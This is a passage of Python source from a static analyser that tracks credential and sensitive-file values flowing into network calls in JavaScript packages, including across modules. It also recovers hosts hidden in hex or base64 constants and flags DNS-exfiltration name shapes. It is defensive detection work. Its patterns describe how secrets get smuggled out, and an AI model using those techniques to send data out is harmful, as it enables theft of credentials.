    destination_origin: str = "unknown"
    destination_host: str | None = None
    # Character index of the destination expression. Filled only when known (for display, not
    # model input).
    destination_offset: int | None = None


def _flow(
    source: str,
    index: _FlowIndex,
    node,
    argument,
    sink: str,
    *,
    carried_in: tuple[str, ...] = (),
    destination_origin: str = "unknown",
    destination_host: str | None = None,
    destination_node=None,
) -> Flow:
    # If the whole argument list is received, sources inside function arguments are excluded
    # from the range, so that signals
    # inside a handler or callback do not connect to this call's flow.
    spans: set[tuple[int, int]] = set()
    for data in _data_arguments(argument) if argument.type == "arguments" else [argument]:
        spans.update(index.source_spans(data))
    return Flow(
        sink=sink,
        offset=byte_to_char(source, node.start_byte),
        sources=tuple(
            (byte_to_char(source, start), byte_to_char(source, end)) for start, end in sorted(spans)
        ),
        carried_in=carried_in,
        destination_origin=destination_origin,
        destination_host=destination_host,
        destination_offset=(
            None if destination_node is None else byte_to_char(source, destination_node.start_byte)
        ),
    )


def flows_to_network(source: str) -> list[Flow]:
    """Finds places where a credential source reaches an argument of a network sink.

    Without a parser, it returns an **empty list**. This signal only means something when it
    claims presence, so when it cannot see, it makes no claim (the opposite direction from the
    fail-open of `classify`: there, not deleting hits is safe; here, not creating signals is
    safe).
    """
    _check_flow_deadline()
    index = _credential_index(source)
    if index is None:
        return []
    handles = _network_handle_names(source)
    return _network_flows(source, index, handles)


def sensitive_file_flows_to_network(source: str) -> list[Flow]:
    """Finds places where a value read from a sensitive file reached a network sink argument."""

    _check_flow_deadline()
    index = _sensitive_file_index(source)
    if index is None:
        return []
    return _network_flows(source, index, frozenset())


_MAX_DESTINATIONS = 16
# A host written as a bare IPv6 address in an options object (`hostname: '::1'`). `_literal_host`
# does not accept this shape.
_BARE_IPV6_HOST = re.compile(r"^(?=[0-9a-f.]*:[0-9a-f.]*:)[0-9a-f:.]{2,45}$", re.I)


def network_destinations(source: str) -> tuple[tuple[str, str | None], ...]:
    """For each network call that can run: (destination source, host written in the code). What is carried in the arguments is not examined.

    The source is the same as `destination_origin` of the flow signal (literal, env, parameter, unknown). The host is the same as
    `destination_host`, and also carries one written as a bare IPv6 address in an options object (`hostname: '::1'`).
    Empty if there is no parser or the parse budget is exceeded.
    """

    if not may_parse(source):
        return ()
    _check_flow_deadline()
    tree = _tree(source)
    if tree is None:
        return ()
    index = _FlowIndex(tree, lambda node, skip=None: False, callback_sources=False)
    handles = _network_handle_names(source)
    local_objects = _local_object_names(source)
    aliases = _callee_aliases(source)
    found: list[tuple[str, str | None]] = []
    for position, node in enumerate(index.calls):
        if len(found) >= _MAX_DESTINATIONS:
            break
        if position % 512 == 0:
            _check_flow_deadline()
        fn = node.child_by_field_name("function")
        args = node.child_by_field_name("arguments")
        if (
            fn is None
            or args is None
            or index.local_function(node) is not None
            or not _is_network_call(fn, handles, local_objects, aliases)
        ):
            continue
        _, destination = _request_slots(fn, args, handles, index, aliases)
        origin, host = _destination_origin(
            destination,
            index,
            dns=_normalize_callee(_text(fn).lower()).startswith("dns"),
        )
        literal = _unwrap(destination)
        if (
            origin == "literal"
            and host is None
            and literal is not None
            and literal.type == "string"
        ):
            text = _text(literal)[1:-1]
            host = text.lower() if _BARE_IPV6_HOST.match(text) else None
        found.append((origin, host))
    return tuple(found)


def _data_arguments(args) -> list:
    """Arguments of a network call that are data: function values excluded.

    The handler in `app.post('/path', (req, res) => { ... process.env.X ... })` is code that runs later, not
    a value sent out by this call (sinks inside it are indexed separately). Counting functions as arguments would make
    route registration look like a send.
    """
    return [
        arg
        for arg in args.named_children
        if arg.type != "comment" and arg.type not in _FUNCTION_VALUE_TYPES
    ]


# -- Values across files -------------------------------------------------------------
# Summarize what another file in the package exports (`require('./a')`, `import ... from './a'`),
# and in the calling file use that summary as a source or sink. The summary looks only one level:
# the summary of a file
# that the summarized file calls in turn is not used.


@dataclass(frozen=True, slots=True)
class ModuleSummary:
    """Facts about what one file exports that are used in the flow."""

    # Exported names that carry a credential value. "" is the module value itself
    # (`module.exports = ...`, `export default`).
    values: frozenset[str] = frozenset()
    # Exported functions whose return value carries a credential.
    returns: frozenset[str] = frozenset()
    # Exported function names.
    functions: frozenset[str] = frozenset()
    # (exported function, parameter position, inner sink that value reaches).
    sinks: tuple[tuple[str, int, Flow], ...] = ()
    # Does not call other modules: the sinks of the exported functions are exactly `sinks`.
    # Otherwise the caller
    # judges a call whose sink is not in the summary by name, as before.
    closed: bool = False

    def __bool__(self) -> bool:
        return bool(self.values or self.returns or self.functions or self.sinks)


_LOCAL_SPECIFIER = re.compile(
    r"""\b(?:require\s*\(\s*|from\s+|import\s*\(\s*)['"](\.{1,2}/[^'"\n]*)['"]"""
)
_EXPORT_TEXT = re.compile(r"\bmodule\.exports\b|\bexports\s*(?:\.|\[)|^\s*export\b", re.M)
_EXPORT_TARGET = re.compile(r"(?:module\.)?exports(?:\.([\w$]+)|\[['\"]([\w$]+)['\"]\])")
_MODULE_REFERENCE_TEXT = re.compile(r"\brequire\s*\(|\bimport\b")
# Methods that the caller treats as network APIs by name alone (`_NETWORK_CALL`).
_SINK_NAME_TEXT = re.compile(r"\b(?:post|put|patch|request|fetch|sendBeacon)\b", re.I)
_MAX_MODULE_SINKS = 16


def flow_text(source: str) -> tuple[bool, bool]:
    """(is there credential source text, is there network sink text): a cheap gate."""

    return bool(_FLOW_SOURCE_TEXT.search(source)), bool(_FLOW_SINK_TEXT.search(source))


def local_module_specifiers(source: str) -> tuple[str, ...]:
    """Module references starting with `./` or `../` (deduplicated, in order of appearance)."""

    return tuple(dict.fromkeys(match.group(1) for match in _LOCAL_SPECIFIER.finditer(source)))[:32]


def _object_exports(obj) -> list[tuple[str, Any]]:
    out: list[tuple[str, Any]] = []
    for member in obj.named_children:
        if member.type == "pair":
            name = _property_name(member.child_by_field_name("key"))
            value = member.child_by_field_name("value")
            if name is not None and value is not None:
                out.append((name, value))
        elif member.type == "method_definition":
            name = _property_name(member.child_by_field_name("name"))
            if name is not None:
                out.append((name, member))
        elif member.type == "shorthand_property_identifier":
            out.append((_text(member), member))
    return out


def _module_exports(root) -> list[tuple[str, Any]]:
    """(name, value or function node) that this file exports. The module value itself has the name ""."""

    out: list[tuple[str, Any]] = []
    stack, seen = [root], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        kind = node.type
        if kind == "assignment_expression":
            left, right = node.child_by_field_name("left"), node.child_by_field_name("right")
            if left is not None and right is not None:
                target = re.sub(r"\s+", "", _text(left))
                if target == "module.exports":
                    value = _unwrap(right)
                    if value is not None and value.type == "object":
                        # For an object literal, look at each property
                        # separately. Looking at it as a whole lets one
                        # property's source taint all of it.
                        out.extend(_object_exports(value))
                    else:
                        out.append(("", right))
                else:
                    match = _EXPORT_TARGET.fullmatch(target)
                    if match:
                        out.append((match.group(1) or match.group(2), right))
        elif kind == "export_statement":
            default = any(child.type == "default" for child in node.children)
            declaration = node.child_by_field_name("declaration")
            value = node.child_by_field_name("value")
            if declaration is not None:
                if declaration.type in (*_HOISTED, "class_declaration"):
                    name = declaration.child_by_field_name("name")
                    if default:
                        out.append(("", declaration))
                    elif name is not None:
                        out.append((_text(name), declaration))
                elif declaration.type in ("lexical_declaration", "variable_declaration"):
                    for declarator in declaration.named_children:
                        name = declarator.child_by_field_name("name")
                        init = declarator.child_by_field_name("value")
                        if name is not None and name.type == "identifier" and init is not None:
                            out.append((_text(name), init))
            elif value is not None and default:
                out.append(("", value))
            else:
                for clause in node.named_children:
                    if clause.type != "export_clause":
                        continue
                    for spec in clause.named_children:
                        name, alias = (
                            spec.child_by_field_name("name"),
                            spec.child_by_field_name("alias"),
                        )
                        if name is not None:
                            exported = _text(alias if alias is not None else name)
                            out.append(("" if exported == "default" else exported, name))
        stack.extend(node.named_children)
    return out


def _export_functions(index: _FlowIndex, node) -> tuple:
    node = _unwrap(node)
    if node is None:
        return ()
    if node.type in _HOISTED or node.type == "method_definition":
        return (node,)
    return index._functions_at(node)


def _exported_functions(index: _FlowIndex, exports) -> tuple[dict[str, tuple], list, set[int]]:
    """Exported name -> functions, non-function property values, and ids of export nodes expanded into properties.

    If the module value itself is bound to a name that is an object literal (`module.exports = api`), its properties count as exported separately.
    """

    functions_of: dict[str, tuple] = {}
    members: list[tuple[str, Any]] = []
    expanded: set[int] = set()
    for name, node in exports:
        functions = _export_functions(index, node)
        if functions:
            functions_of[name] = functions
            continue
        target = _unwrap(node)
        if name != "" or target is None or target.type != "identifier":
            continue
        key = index.key_of(target)
        shape = index._shape(key) if key is not None else None
        if shape is None or shape[0] != "object":
            continue
        expanded.add(node.id)
        for member, value in _object_exports(shape[1]):
            member_functions = _export_functions(index, value)
            if member_functions:
                functions_of[member] = member_functions
            else:
                members.append((member, value))
    return functions_of, members, expanded


def module_summary(source: str) -> ModuleSummary:
    """Facts used in the flow when another file calls this file. An empty summary if there is no parser or nothing is exported."""

    if not may_parse(source) or not _EXPORT_TEXT.search(source):
        return ModuleSummary()
    has_source, has_sink = _FLOW_SOURCE_TEXT.search(source), _FLOW_SINK_TEXT.search(source)
    closed = not _MODULE_REFERENCE_TEXT.search(source)
    if not has_source and not has_sink and (not closed or not _SINK_NAME_TEXT.search(source)):
        # Calls another module without any source or sink text: an exported function may
        # pass values there, so it is unknown.
        # The caller looks at that call by name, as before.
        return ModuleSummary()
    tree = _tree(source)
    if tree is None:
        return ModuleSummary()
    exports = _module_exports(tree.root_node)
    if not exports:
        return ModuleSummary()
    if not has_source and not has_sink:
        # A module that calls nothing and uses no network, but may have a function with a
        # sink name (such as `post`).
        # Only the exported function names are kept, so the caller does not mistake that
        # name for a network API.
        index = _FlowIndex(tree, lambda node, skip=None: False, callback_sources=False)
        functions_of, _, _ = _exported_functions(index, exports)
        return ModuleSummary(functions=frozenset(functions_of), closed=True)

    found: dict[str, Any] = {}

    def exported(index: _FlowIndex) -> list:
        found["functions"], found["members"], found["expanded"] = _exported_functions(
            index, exports
        )
        return [function for functions in found["functions"].values() for function in functions]

    index = _FlowIndex(tree, _has_source, callback_sources=False, exports=exported)
    functions_of, members, expanded = found["functions"], found["members"], found["expanded"]
    candidates = [
        (name, node)
        for name, node in (*exports, *members)
        if name not in functions_of and node.id not in expanded
    ]
    values = frozenset(name for name, node in candidates if has_source and index.carries(node))
    returns = frozenset(
        name
        for name, functions in functions_of.items()
        if has_source
        and any(
            index._resolves(index.returns.get(function.id, _NO_LABELS)) for function in functions
        )
    )
    sinks: list[tuple[str, int, Flow]] = []
    if has_sink and functions_of:
        sinks = _module_sinks(source, index, functions_of)
    return ModuleSummary(values, returns, frozenset(functions_of), tuple(sinks), closed)


def _module_sinks(source: str, index: _FlowIndex, functions_of: dict[str, tuple]) -> list:
    """Network sinks that an exported function's parameters reach."""

    handles = _network_handle_names(source)
    local_objects = _local_object_names(source)
    aliases = _callee_aliases(source)
    params = {
        (name, position): index.param_label[(function.id, position)]
        for name, functions in functions_of.items()
        for function in functions
        for position in range(len(_positional_params(function)))
        if (function.id, position) in index.param_label
    }
    out: list[tuple[str, int, Flow]] = []
    for position, node in enumerate(index.calls):
        if len(out) >= _MAX_MODULE_SINKS:
            break
        if position % 512 == 0:
            _check_flow_deadline()
        fn = node.child_by_field_name("function")
        args = node.child_by_field_name("arguments")
        if (
            fn is None
            or args is None
            or index.local_function(node) is not None
            or not _is_network_call(fn, handles, local_objects, aliases)
        ):
            continue
        reached = index.label_closure(index._labels_of(args))
        hits = [(name, pos) for (name, pos), label in params.items() if label in reached]
        if not hits:
            continue
        carried, destination = _request_slots(fn, args, handles, index, aliases)
        origin, host = _destination_origin(
            destination, index, dns=_normalize_callee(_text(fn).lower()).startswith("dns")
        )
        for name, pos in hits:
            label = params[(name, pos)]
            roles = tuple(
                sorted(
                    {
                        role
                        for slot, role in carried
                        if label in index.label_closure(index.value_labels(slot))
                    }
                )
            )
            out.append(
                (
                    name,
                    pos,
                    Flow(
                        sink=_text(fn),
                        offset=byte_to_char(source, node.start_byte),
                        carried_in=roles,
                        destination_origin=origin,
                        destination_host=host,
                    ),
                )
            )
    return out


# Names in the caller that point to a module: name -> (specifier, exported name). If the exported
# name is None,
# it is the module value itself (`require` result, default import); if "*", it is a namespace
# (`import * as m`).
_Binding = tuple[str, str | None]


def _required_specifier(node) -> str | None:
    node = _unwrap(node)
    if node is None or node.type != "call_expression":
        return None
    fn = node.child_by_field_name("function")
    args = node.child_by_field_name("arguments")
    if fn is None or _text(fn) != "require" or args is None or len(args.named_children) != 1:
        return None
    return _string_value(args.named_children[0])


@lru_cache(maxsize=4)
def _module_bindings(source: str, specifiers: frozenset[str]) -> dict[str, _Binding]:
    tree = _tree(source)
    if tree is None:
        return {}
    found: defaultdict[str, set] = defaultdict(set)
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        stack.extend(node.named_children)
        if node.type in ("variable_declarator", "assignment_expression"):
            declarator = node.type == "variable_declarator"
            target = node.child_by_field_name("name" if declarator else "left")
            value = node.child_by_field_name("value" if declarator else "right")
            if target is None:
                continue
            spec = _required_specifier(value)
            if spec not in specifiers:
                if target.type == "identifier":
                    found[_text(target)].add(("", "?"))
                continue
            if target.type == "identifier":
                found[_text(target)].add((spec, None))
            elif target.type == "object_pattern":
                for child in target.named_children:
                    if child.type == "shorthand_property_identifier_pattern":
                        found[_text(child)].add((spec, _text(child)))
                    elif child.type == "pair_pattern":
                        key = _property_name(child.child_by_field_name("key"))
                        local = child.child_by_field_name("value")
                        if key is not None and local is not None and local.type == "identifier":
                            found[_text(local)].add((spec, key))
        elif node.type == "import_statement":
            source_node = node.child_by_field_name("source")
            spec = _string_value(source_node) if source_node is not None else None
            if spec not in specifiers:
                continue
            for clause in node.named_children:
                if clause.type != "import_clause":
                    continue
                for part in clause.named_children:
                    if part.type == "identifier":
                        found[_text(part)].add((spec, None))
                    elif part.type == "namespace_import":
                        for ident in part.named_children:
                            if ident.type == "identifier":
                                found[_text(ident)].add((spec, "*"))
                    elif part.type == "named_imports":
                        for item in part.named_children:
                            imported = item.child_by_field_name("name")
                            alias = item.child_by_field_name("alias")
                            if imported is not None:
                                local = _text(alias if alias is not None else imported)
                                name = _text(imported)
                                found[local].add((spec, None if name == "default" else name))
    return {
        name: next(iter(targets))
        for name, targets in found.items()
        if len(targets) == 1 and next(iter(targets))[0]
    }


class _ModuleView:
    """The local modules as seen from one calling file."""

    def __init__(self, source: str, modules: tuple[tuple[str, ModuleSummary], ...]) -> None:
        self.summaries = dict(modules)
        self.bindings = _module_bindings(source, frozenset(self.summaries))

    def _object(self, node) -> ModuleSummary | None:
        """The summary if the expression points at the module value itself or a namespace."""

        node = _unwrap(node)
        if node is None:
            return None
        if node.type == "identifier":
            binding = self.bindings.get(_text(node))
            if binding is not None and binding[1] in (None, "*"):
                return self.summaries.get(binding[0])
            return None
        spec = _required_specifier(node)
        return None if spec is None else self.summaries.get(spec)

    def export_at(self, node) -> tuple[ModuleSummary, str] | None:
        """The (module summary, exported name) this expression points at."""

        node = _unwrap(node)
        if node is None:
            return None
        if node.type == "identifier":
            binding = self.bindings.get(_text(node))
            if binding is None or binding[1] == "*":
                return None
            summary = self.summaries.get(binding[0])
            return None if summary is None else (summary, binding[1] or "")
        if node.type == "member_expression":
            summary = self._object(node.child_by_field_name("object"))
            name = _property_name(node.child_by_field_name("property"))
            return None if summary is None or name is None else (summary, name)
        spec = _required_specifier(node)
        summary = None if spec is None else self.summaries.get(spec)
        return None if summary is None else (summary, "")

    def is_source(self, node) -> bool:
        """Is a single node (not a subtree) a credential value or return value exported by a module?"""

        if node.type == "call_expression":
            found = self.export_at(node.child_by_field_name("function"))
            return found is not None and found[1] in found[0].returns
        if node.type in ("identifier", "member_expression"):
            found = self.export_at(node)
            return found is not None and found[1] in found[0].values
        return False

    def has_source(self, node, skip: Callable[[Any], bool] | None = None) -> bool:
        if _has_source(node, skip):
            return True
        stack, seen = [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if skip is not None and skip(cur):
                continue
            if self.is_source(cur):
                return True
            stack.extend(cur.named_children)
        return False


def may_flow_across_modules(source: str, modules: tuple[tuple[str, ModuleSummary], ...]) -> bool:
    """Can adding local module summaries make a flow hold (a cheap gate)?"""

    if not modules or not may_parse(source):
        return False
    values = any(summary.values or summary.returns for _, summary in modules)
    sinks = any(summary.sinks for _, summary in modules)
    return bool(
        (values or _FLOW_SOURCE_TEXT.search(source)) and (sinks or _FLOW_SINK_TEXT.search(source))
    )


@_per_tree(maxsize=4)
def _module_credential_index(
    source: str, modules: tuple[tuple[str, ModuleSummary], ...]
) -> tuple[_FlowIndex, _ModuleView] | None:
    tree = _tree(source)
    if tree is None:
        return None
    view = _ModuleView(source, modules)
    return _FlowIndex(tree, view.has_source, callback_sources=False), view


def flows_to_network_across_modules(
    source: str, modules: tuple[tuple[str, ModuleSummary], ...]
) -> list[Flow]:
    """`flows_to_network` plus the values and sinks that local modules export."""

    _check_flow_deadline()
    built = _module_credential_index(source, modules)
    if built is None:
        return []
    index, view = built
    handles = _network_handle_names(source)
    return _network_flows(source, index, handles, view)


def _network_flows(
    source: str, index: _FlowIndex, handles: frozenset[str], modules: _ModuleView | None = None
) -> list[Flow]:
    """Network calls that can run and whose arguments carry a source's value.

    If `modules` is given, a call to a function exported by a local module is judged as that summary's sink.
    """

    local_objects = _local_object_names(source)
    aliases = _callee_aliases(source)
    flows: list[Flow] = []
    for position, node in enumerate(index.calls):
        if len(flows) >= 5:
            break
        if position % 512 == 0:
            _check_flow_deadline()
        fn = node.child_by_field_name("function")
        args = node.child_by_field_name("arguments")
        exported = modules.export_at(fn) if modules is not None and fn is not None else None
        if exported is not None and exported[1] in exported[0].functions:
            # A function in another file is judged by where its parameter reaches a
            # real sink in that file.
            if args is not None and index.local_function(node) is None:
                flow = _module_sink_flow(source, index, node, fn, args, *exported)
                if flow is not None:
                    flows.append(flow)
                    continue
            if exported[0].closed:
                # There is no way to pass it to another module: even if the name
                # is `post`, it is not a network API.
                continue
        if (
            fn is not None
            and args is not None
            # A function defined in this file is not a network API even if it is named
            # `request`. If it calls a real
            # API inside, that call becomes the sink, and the value enters along the
            # parameter.
            and index.local_function(node) is None
            and _is_network_call(fn, handles, local_objects, aliases)
            and any(index.carries(arg) for arg in _data_arguments(args))
        ):
            carried, destination = _request_slots(fn, args, handles, index, aliases)
            origin, host = _destination_origin(
                destination, index, dns=_normalize_callee(_text(fn).lower()).startswith("dns")
            )
            flows.append(
                _flow(
                    source,
                    index,
                    node,
                    args,
                    _text(fn),
                    carried_in=tuple(
                        sorted({role for slot, role in carried if index.carries_value(slot)})
                    ),
                    destination_origin=origin,
                    destination_host=host,
                    destination_node=destination,
                )
            )
    return flows


def _module_sink_flow(source, index, node, fn, args, summary: ModuleSummary, name: str):
    positional = []
    for arg in args.named_children:
        if arg.type == "spread_element":
            break
        positional.append(arg)
    for export, position, inner in summary.sinks:
        if export != name or position >= len(positional) or not index.carries(positional[position]):
            continue
        return _flow(
            source,
            index,
            node,
            positional[position],
            f"{_text(fn)} → {inner.sink}",
            carried_in=inner.carried_in,
            destination_origin=inner.destination_origin,
            destination_host=inner.destination_host,
        )
    return None


# -- Separating where in the request --------------------------------------------------
# Even in the same credential flow, one carried in an auth header differs from one carried in the
# body,
# and a destination set by the code differs from one set by the user. Here only the facts are
# extracted
# and no verdict is made.

_URL_KEYS = frozenset(
    {
        "url",
        "baseurl",
        "uri",
        "href",
        "host",
        "hostname",
        "origin",
        "path",
        "port",
        "protocol",
        "params",
        "searchparams",
        "qs",
        "query",
    }
)
_HEADER_KEYS = frozenset({"headers", "auth", "authorization"})
_BODY_KEYS = frozenset({"body", "data", "json", "form", "formdata", "multipart"})
_DESTINATION_KEYS = ("url", "baseurl", "uri", "href", "hostname", "host", "origin")
_URL_HOST = re.compile(r"^[a-z][a-z0-9+.-]*://(?:[^@/?#]*@)?(\[[^\]]*\]|[^:/?#]+)", re.I)


def _unwrap(node):
    while node is not None and node.type in (
        "parenthesized_expression",
        "await_expression",
        "non_null_expression",
        "as_expression",
        "satisfies_expression",
    ):
        inner = [c for c in node.named_children]
        node = inner[0] if inner else None
    return node


def _property_key(pair) -> str | None:
    key = pair.child_by_field_name("key")
    if key is None:
        return None
    text = _text(key)
    if key.type == "string":
        text = text[1:-1]
    return text.lower()


def _object_slots(obj, url_role: str = "url") -> list[tuple[Any, str]]:
    """Splits the properties of a config object by position."""

    slots: list[tuple[Any, str]] = []
    for child in obj.named_children:
        if child.type == "pair":
            key, value = _property_key(child), child.child_by_field_name("value")
            if value is None:
                continue
        elif child.type == "shorthand_property_identifier":
            key, value = _text(child).lower(), child
        else:
            slots.append((child, "other"))
            continue
        if key in _HEADER_KEYS:
            role = "headers"
        elif key in _BODY_KEYS:
            role = "body"
        elif key in _URL_KEYS:
            role = url_role
        else:
            role = "other"
        slots.append((value, role))
    return slots


def _object_destination(obj):
    by_key = {}
    for child in obj.named_children:
        if child.type == "pair":
            value = child.child_by_field_name("value")
            key = _property_key(child)
            if key is not None and value is not None:
                by_key.setdefault(key, value)
        elif child.type == "shorthand_property_identifier":
            by_key.setdefault(_text(child).lower(), child)
    for key in _DESTINATION_KEYS:
        if key in by_key:
            return by_key[key]
    return None


def _single_object(node, index: _FlowIndex):
    """The object literal as is, or, for a variable holding only one object literal, that literal."""

    node = _unwrap(node)
    if node is None:
        return None
    if node.type == "object":
        return node
    if node.type == "identifier":
        values = [index.assignments[i].value for i in index._reaching(node)]
        values = [_unwrap(v) for v in values if v is not None]
        if len(values) == 1 and values[0] is not None and values[0].type == "object":
            return values[0]
    return None


def _handle_destination(fn, handles: frozenset[str], index: _FlowIndex):
    """The destination expression of the network call that created the `req` in `req.write(...)`."""

    obj = fn.child_by_field_name("object") if fn.type == "member_expression" else None
    if obj is None or obj.type != "identifier":
        return None
    for i in index._reaching(obj):
        value = _unwrap(index.assignments[i].value)
        if value is None or value.type != "call_expression":
            continue
        call_fn, call_args = (
            value.child_by_field_name("function"),
            value.child_by_field_name("arguments"),
        )
        if call_fn is not None and call_args is not None and _is_network_call(call_fn):
            return _request_slots(call_fn, call_args, handles, index)[1]
    return None


def _request_slots(
    fn,
    args,
    handles: frozenset[str],
    index: _FlowIndex,
    aliases: dict[str, str] | None = None,
) -> tuple[list[tuple[Any, str]], Any]:
    """Splits network call arguments into a (node, position) list and a destination expression."""

    name = _canonical_callee(_normalize_callee(_text(fn).lower()), aliases)
    receiver, _, method = name.rpartition(".")
    positional = _data_arguments(args)
    slots: list[tuple[Any, str]] = []
    destination = None

    def as_config(node) -> None:
        nonlocal destination
        obj = _single_object(node, index)
        if obj is not None:
            slots.extend(_object_slots(obj))
            if destination is None:
                destination = _object_destination(obj)
        else:
            slots.append((node, "other"))

    def as_url_or_config(node) -> None:
        nonlocal destination
        if _single_object(node, index) is not None:
            as_config(node)
        else:
            slots.append((node, "url"))
            if destination is None:
                destination = node

    if receiver in handles and method in _HANDLE_SINK_METHODS:
        slots.extend((a, "body") for a in positional)
        return slots, _handle_destination(fn, handles, index)
    if receiver.startswith("dns"):
        if positional:
            slots.append((positional[0], "url"))
            destination = positional[0]
        slots.extend((a, "other") for a in positional[1:])
        return slots, destination
    if method in ("post", "put", "patch") and receiver:
        roles = ("url", "body", "config")
    elif method == "sendbeacon":
        roles = ("url", "body")
    else:
        roles = ("url", "config")
    for position, arg in enumerate(positional):
        role = roles[position] if position < len(roles) else "config"
        if role == "url":
            as_url_or_config(arg)
        elif role == "body":
            slots.append((arg, "body"))
        else:
            as_config(arg)
    return slots, destination


def _mentions_process_input(node) -> bool:
    """Whether it reads `process.env` or `process.argv`, which are values the user sets in the execution environment."""

    stack, seen = [node], 0
    while stack and seen < 2000:
        cur = stack.pop()
        seen += 1
        if cur.type == "member_expression":
            body = re.sub(r"\s+", "", _text(cur)).lower()
            if body.startswith(("process.env", "process.argv")):
                return True
        stack.extend(cur.children)
    return False


_BARE_HOST = re.compile(
    r"^((?:[a-z0-9-]+\.)+[a-z]{2,}|\d{1,3}(?:\.\d{1,3}){3}|localhost)(?::\d+)?(?:[/?#]|$)", re.I
)


def _literal_host(text: str) -> str | None:
    """The `h` in `https://h/...`. Also accepts a value with only a host and no scheme (`hostname: "h"`)."""

    match = _URL_HOST.match(text) or _BARE_HOST.match(text)
    return match.group(1).lower() if match else None


_DOMAIN_SUFFIX = re.compile(r"\.((?:[a-z0-9-]+\.)+[a-z]{2,})\.?$", re.I)


def _literal_suffix_domain(node) -> str | None:
    """Whether the **end** of a concatenated host name is a domain written in the code: `value + ".x.tld"`.

    In a DNS exfiltration shape, the value goes in the leading label and the receiving side is
    the domain at the end.
    """

    node = _unwrap(node)
    if node is None:
        return None
    if node.type == "binary_expression":
        operator = node.child_by_field_name("operator")
        if operator is None or _text(operator) != "+":
            return None
        return _literal_suffix_domain(node.child_by_field_name("right"))
    if node.type in ("string", "template_string"):
        match = _DOMAIN_SUFFIX.search(_text(node)[1:-1])
        return match.group(1).lower() if match else None
    return None


# String methods that keep the value's source unchanged when appended to a decoded value.
_DECODED_STRING_METHODS = frozenset({"toString", "trim"})


def _is_constant_text(node, index: _FlowIndex) -> bool:
    """Is it a string written in the code: a literal, a value joined from literal pieces, or a variable assigned only such values?"""

    node = _unwrap(node)
    if node is None:
        return False
    if _literal_text(node) is not None or _joined_literal_text(node) is not None:
        return True
    if node.type != "identifier":
        return False
    values = [index.assignments[i].value for i in index._reaching(node)]
    return bool(values) and all(
        value is not None
        and (
            _literal_text(value) is not None
            or _joined_literal_text(_unwrap(value) or value) is not None
        )
        for value in values
    )


def _decodes_constant(node, index: _FlowIndex) -> bool:
    """Is it `Buffer.from(<constant>, 'hex'|'base64'|'base64url')` or `atob(<constant>)` (including a trailing `.toString()`)?

    It decodes a value written in the code, which hides the destination address from plain view.
    If the decoded value comes from a response, a config or an execution argument, it does not count here.
    """

    node = _unwrap(node)
    while node is not None and node.type == "call_expression":
        fn = node.child_by_field_name("function")
        if fn is None or fn.type != "member_expression":
            break
        prop = fn.child_by_field_name("property")
        if prop is None or _text(prop) not in _DECODED_STRING_METHODS:
            break
        node = _unwrap(fn.child_by_field_name("object"))
    if node is None or node.type != "call_expression":
        return False
    fn = node.child_by_field_name("function")
    args = node.child_by_field_name("arguments")
    if fn is None or args is None or not args.named_children:
        return False
    positional = args.named_children
    name = _normalize_callee(_text(fn)).replace(" ", "")
    if name == "Buffer.from":
        if len(positional) < 2 or _string_value(positional[1]) not in _DECODE_ENCODINGS:
            return False
    elif name != "atob" and not _names_decoder(fn, frozenset()):
        return False
    return _is_constant_text(positional[0], index)


# Length limit (characters before decoding) used when resolving a decoded value as a host. A value
# that hides an address is short.
_MAX_DECODED_TEXT = 4096
# `.toString(encoding)` that turns decoded bytes into characters. With another encoding (such as
# `hex`) the result is not address text.
_TEXT_ENCODINGS = {
    "utf8": "utf-8",
    "utf-8": "utf-8",
    "ascii": "ascii",
    "latin1": "latin-1",
    "binary": "latin-1",
}
_DECODED_HOST = re.compile(r"[a-z0-9.-]+|\[[0-9a-f:.]+\]")


def _constant_text(node, index: _FlowIndex) -> str | None:
    """A single piece of text written in the code: a literal, joined literals, or a variable assigned only the same text. None if the branches differ."""

    node = _unwrap(node)
    if node is None:
        return None
    text = _literal_text(node)
    if text is None:
        text = _joined_literal_text(node)
    if text is not None or node.type != "identifier":
        return text
    values = {
        _literal_text(value) or _joined_literal_text(_unwrap(value) or value)
        for value in (index.assignments[i].value for i in index._reaching(node))
        if value is not None
    }
    return values.pop() if len(values) == 1 else None


def _decoded_host(node, index: _FlowIndex) -> str | None:
    """The host of the address obtained by statically decoding an expression that is `_decodes_constant`. None if it is not shaped like an address.

    The code is not run. Literal text is only decoded as hex or base64.
    """

    node = _unwrap(node)
    encoding = "utf-8"
    while node is not None and node.type == "call_expression":
        fn = node.child_by_field_name("function")
        if fn is None or fn.type != "member_expression":
            break
        prop = fn.child_by_field_name("property")
        if prop is None or _text(prop) not in _DECODED_STRING_METHODS:
            break
        args = node.child_by_field_name("arguments")
        named = [a for a in args.named_children if a.type != "comment"] if args else []
        if _text(prop) == "toString" and named:
            chosen = _TEXT_ENCODINGS.get(_string_value(named[0]) or "")
            if chosen is None:
                return None
            encoding = chosen
        node = _unwrap(fn.child_by_field_name("object"))
    if node is None or node.type != "call_expression":
        return None
    fn = node.child_by_field_name("function")
    args = node.child_by_field_name("arguments")
    if fn is None or args is None:
        return None
    positional = [a for a in args.named_children if a.type != "comment"]
    if not positional:
        return None
    scheme = "base64"
    if _normalize_callee(_text(fn)).replace(" ", "") == "Buffer.from":
        scheme = _string_value(positional[1]) if len(positional) > 1 else None
    text = _constant_text(positional[0], index)
    if text is None or scheme is None or len(text) > _MAX_DECODED_TEXT:
        return None
    try:
        if scheme == "hex":
            raw = bytes.fromhex(text)
        else:
            # Node's `base64` decoding also accepts URL-safe characters (`-`, `_`).
            compact = re.sub(r"\s+", "", text).replace("-", "+").replace("_", "/")
            raw = base64.b64decode(compact + "=" * (-len(compact) % 4), validate=True)
        decoded = raw.decode(encoding).strip()
    except (ValueError, UnicodeError):
        return None
    host = _literal_host(decoded)
    return host if host is not None and _DECODED_HOST.fullmatch(host) else None


def _destination_origin(
    node, index: _FlowIndex, depth: int = 0, *, dns: bool = False
) -> tuple[str, str | None]:
    """Origin of the destination expression, and its host if it is an address written in the code.

    For `dns`, the trailing domain of the concatenated name is treated as the receiving side.
    """

    node = _unwrap(node)
    if dns and node is not None and node.type in ("binary_expression", "template_string"):
        left = node.child_by_field_name("left") if node.type == "binary_expression" else None
        unwrapped_left = _unwrap(left)
        starts_literal = (
            node.type == "template_string" and not _text(node)[1:].startswith("${")
        ) or (unwrapped_left is not None and unwrapped_left.type == "string")
        if not starts_literal:
